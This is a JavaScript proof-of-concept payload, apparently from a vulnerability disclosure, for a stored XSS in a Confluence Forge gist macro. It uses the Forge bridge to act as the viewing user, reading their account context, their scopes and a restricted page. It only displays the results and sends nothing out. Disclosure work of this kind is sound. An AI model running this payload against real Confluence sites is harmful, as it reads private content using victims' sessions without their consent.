/* H-01 P2 visual PoC: benign Forge-bridge calls as the viewing user.
   Loaded via the gist-code-macro `gistUrl` (stored XSS) from jsDelivr.
   Renders only into the app iframe DOM; no exfiltration, no writes. */
(function () {
  var out = document.getElementById('gist-container') || document.body;
  out.innerHTML = '';
  function line(k, v) {
    var d = document.createElement('div');
    d.className = 'p2-line';
    d.textContent = k + ': ' + v;
    out.appendChild(d);
  }
  var bridge = window.__bridge;
  if (!bridge || typeof bridge.callBridge !== 'function') { line('bridge', 'missing'); return; }
  line('script', 'p2v.js loaded');
  bridge.callBridge('getContext').then(function (ctx) {
    line('Executed as', ctx.accountId);
    line('app.scopes', ((ctx.permissions && ctx.permissions.scopes) || []).join(','));
    return bridge.callBridge('fetchProduct', {
      product: 'confluence',
      restPath: '/wiki/rest/api/user?accountId=' + encodeURIComponent(ctx.accountId),
      fetchRequestInit: { method: 'GET', headers: [['Accept', 'application/json']] }
    }).then(function (u) {
      try { line('display name', JSON.parse(u.body).displayName); } catch (e) { line('display name', 'parse-error'); }
    }).catch(function () {}).then(function () {
      return bridge.callBridge('fetchProduct', {
        product: 'confluence',
        restPath: '/wiki/api/v2/pages/918067',
        fetchRequestInit: { method: 'GET', headers: [['Accept', 'application/json']] }
      });
    });
  }).then(function (r) {
    line('restricted page GET', r.status);
    var title = '(none)';
    try { title = JSON.parse(r.body).title || '(no title)'; } catch (e) {}
    line('page title', title);
  }).catch(function (e) {
    line('error', String(e).slice(0, 200));
  });
})();
